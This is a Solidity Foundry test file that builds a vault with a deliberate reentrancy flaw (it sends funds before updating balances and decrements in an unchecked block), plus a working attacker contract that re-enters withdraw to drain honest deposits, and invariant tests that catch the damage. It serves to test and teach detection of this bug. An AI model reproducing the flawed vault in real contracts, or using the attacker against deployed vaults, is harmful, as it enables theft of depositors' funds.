// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";

/// Vault that sends before zeroing: a re-entrant receiver drains it.
contract CEIVault {
    mapping(address => uint256) public balances;
    uint256 public totalDeposits;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
        totalDeposits += msg.value;
    }

    // BUG SHAPE: interaction before effect
    function withdraw(uint256 amt) external {
        require(balances[msg.sender] >= amt, "insufficient");
        (bool ok,) = msg.sender.call{value: amt}("");
        require(ok, "send failed");
        unchecked {
            // BUG SHAPE: write after the interaction, unchecked as in pre-0.8 forks
            balances[msg.sender] -= amt;
            totalDeposits -= amt;
        }
    }

    receive() external payable {}

    function rawBalanceOf(address who) external view returns (uint256) {
        return balances[who];
    }
}

contract Reenterer {
    CEIVault public vault;
    uint256 public depth;

    constructor(CEIVault v) { vault = v; }

    function attack(uint256 amt) external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw(amt);
    }

    receive() external payable {
        if (depth < 5 && address(vault).balance >= 1 ether) {
            depth++;
            vault.withdraw(1 ether);
        }
    }
}

contract CEIHandler is Test {
    CEIVault public vault;
    address public constant ATTACKER = address(0xA11CE);
    address public reenterer;

    constructor(CEIVault v) { vault = v; }

    /// Scenario: seed the vault with honest deposits, then run the re-entrant withdrawal.
    function scenario(uint256) public {
        vm.deal(address(this), 6 ether);
        vault.deposit{value: 5 ether}(); // honest depositor funds are at risk
        // 1 ether remains to fund the attacker's own deposit
        Reenterer r = new Reenterer(vault);
        reenterer = address(r);
        vm.deal(address(r), 1 ether);
        try r.attack{value: 1 ether}(1 ether) {} catch {}
    }
}

contract CEIInvariantTest is Test {
    CEIVault vault;
    CEIHandler handler;

    function setUp() public {
        vault = new CEIVault();
        handler = new CEIHandler(vault);
        targetContract(address(handler));
    }

    /// A depositor's claim must never exceed what they deposited: a re-entrant withdrawal that
    /// wraps the unchecked decrement leaves a huge claim behind.
    function invariant_claim_never_exceeds_balance() public view {
        if (handler.reenterer() == address(0)) return;
        assertLe(vault.rawBalanceOf(handler.reenterer()), 1 ether, "reentrant withdraw inflated the claim");
    }

    /// Holdings must always cover the sum of recorded balances.
    function invariant_holdings_cover_balances() public view {
        assertGe(address(vault).balance, vault.totalDeposits(), "withdrawals exceeded deposits");
    }
}
